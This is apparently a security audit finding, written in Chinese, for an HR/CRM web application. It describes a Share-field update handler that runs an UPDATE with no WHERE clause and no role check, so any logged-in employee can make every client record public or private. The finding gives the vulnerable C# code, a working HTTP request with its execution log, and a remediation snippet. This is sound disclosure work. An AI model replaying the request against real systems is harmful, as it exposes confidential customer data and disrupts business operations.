# M-12 `ColName_Update` 可对 `HR_Client` 执行无 `WHERE` 的批量更新 → 全员客户一键公开

| 项 | 值 |
|---|---|
| **严重性** | High (CVSS 3.1 估算 7.1 — `AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N`) |
| **漏洞类型** | CWE-862 缺失授权 / CWE-89 无 `WHERE` 的 SQL 更新 / CWE-639 越权 |
| **前置条件** | 任意已登录账号（`System_Form` 类零角色检查） |
| **影响** | 一条请求把**全公司所有客户**的共享位设为公开，任何员工都能读到原本私有的客户资料 |
| **位置** | `src_HRTL_System/HRTL_System/System_Form.cs:711`（`ColName_Update` 的 `Cate=Share` 分支） |
| **PCAP** | `pcap/M12-mass-share-privilege.pcapng`（9.1 KB） |
| **执行日志** | `pcap/M12-mass-share-privilege.log` |
| **重放脚本** | `probe_M12.sh` |
| **状态** | 已在本地实例复现 |

---

## 1. 漏洞代码

`System_Form.cs:705-715`，`ColName_Update` 处理 `Cate` 变更时，`Share` 这一种走的是**写死表名 + 无 `WHERE`**：

```csharp
case "Share":
    d.Add_Del_Update("UPDATE [HR_Client] SET [Share]=" + item.Content);
    break;
```

- 表名 `[HR_Client]` 硬编码；
- `item.Content` 直接拼接（源码注释说明它是 `0` / `1`，但**没有任何取值校验**）；
- **全文没有 `WHERE`** —— SQLite 的 `UPDATE` 无 `WHERE` 即作用于全表。

外层 `ColName_Set_Update` / `ColName_Update` 同样**没有任何角色判断**（`System_Form` 类 `grep '"admin"'` = 0）。

对照其它 `Cate` 分支（`Date`/`DateTime`/`Number`…）都是带 `WHERE` 的、影响面限于本列的语句 —— 唯独 `Share` 这条是全表。

## 2. 利用与证据

前置数据：老板与同事各持一个**私有**客户（`Share=0`）。

```http
POST /AJAX/Data.ashx
Cookie: userToken=emptok        # 普通员工 emp01
FormName=System_Form&Command=ColName_Update
Data=[{"FormName":"Client","ColName":"Share","Cate":"Share","Content":"1","Name":"x"}]
→ True
```

执行日志：

```
-- 代码 (System_Form.cs:711): 固定执行 UPDATE [HR_Client] SET [Share]=<0|1> 全文无 WHERE --
-- 更新前 (全部 Share=0 私有) --
    [('CID1', 'boss', 0), ('CID2', 'col', 0)]
-- 普通员工提交 Content=1 --
True
-- 更新后 (全部 Share=1, 全公司可见) --
    [('CID1', 'boss', 1), ('CID2', 'col', 1)]
-- 普通员工随即能读到老板的客户 --
   可见客户数: 2
     同事的机密客户
     老板的机密客户
```

一个普通员工的文件 `/AJAX/Data.ashx` 请求，就把**全表**客户的 `Share` 从 0 翻成 1，随后自己立即能读到契约里原本只有老板可见的客户。

把 `Content` 设为 `0` 则反向操作：把全公司客户全部改为私有，制造业务中断（销售看不到共享池）。

## 3. 与 H-2 的区别

`H-2` 是**读侧**绕过（`Search.Share` 注入让查询忽略共享位，读写权限本身没变）。
`M-12` 是**写侧**篡改（真的把共享位持久化改掉），影响的是**所有用户与所有客户**，且不依赖注入 —— 走的是正常的业务参数 `Content`。危害面比 H-2 更宽，且更隐蔽（管理员看列表只会觉得"大家都共享了"）。

## 4. 危害

- 一次性泄漏全公司客户资产的可见性边界（客户名、联系人、金额、跟进记录、合同文件随 `Share` 一起放开）；
- 反向利用可造成全司销售瘫痪；
- **无痕迹**：`HR_Client` 没有"谁改的共享位"字段，事后无法追责，只能靠 `HR_System_Log`（而日志本身见 M-13）；
- 可重复触发，也可通过 `Content` 传入其它数字造成意外状态。

## 5. 修复

```csharp
case "Share":
    // 1) 只有 admin 能改共享策略
    if (await sc.Get_UserName() != "admin") return "无权修改共享设置";
    // 2) Content 必须白名单
    if (item.Content != "0" && item.Content != "1") return "参数非法";
    // 3) 若确实需要"批量共享"，改为按 ClientID 显式列表
    d.Add_Del_Update("UPDATE [HR_Client] SET [Share]=" + item.Content
                   + " WHERE [ClientID] IN (" + SafeIdList(ids) + ")");
    // 4) 记录审计：操作者/时间/影响行数
```

要点：

1. **凡是无 `WHERE` 的 `UPDATE`/`DELETE` 都必须视为高危** —— 建议全局 grep 一次 `Add_Del_Update("UPDATE ... )` 里不含 `WHERE` 的语句并逐条复核；
2. `Cate` 是客户端可控枚举，`switch` 的每个分支都要独立做前置校验，不能靠"外层看起来是配置操作"；
3. 批量类操作应改为"显式 ID 列表 + 二次确认 + 审计"，而非"全表默认"。
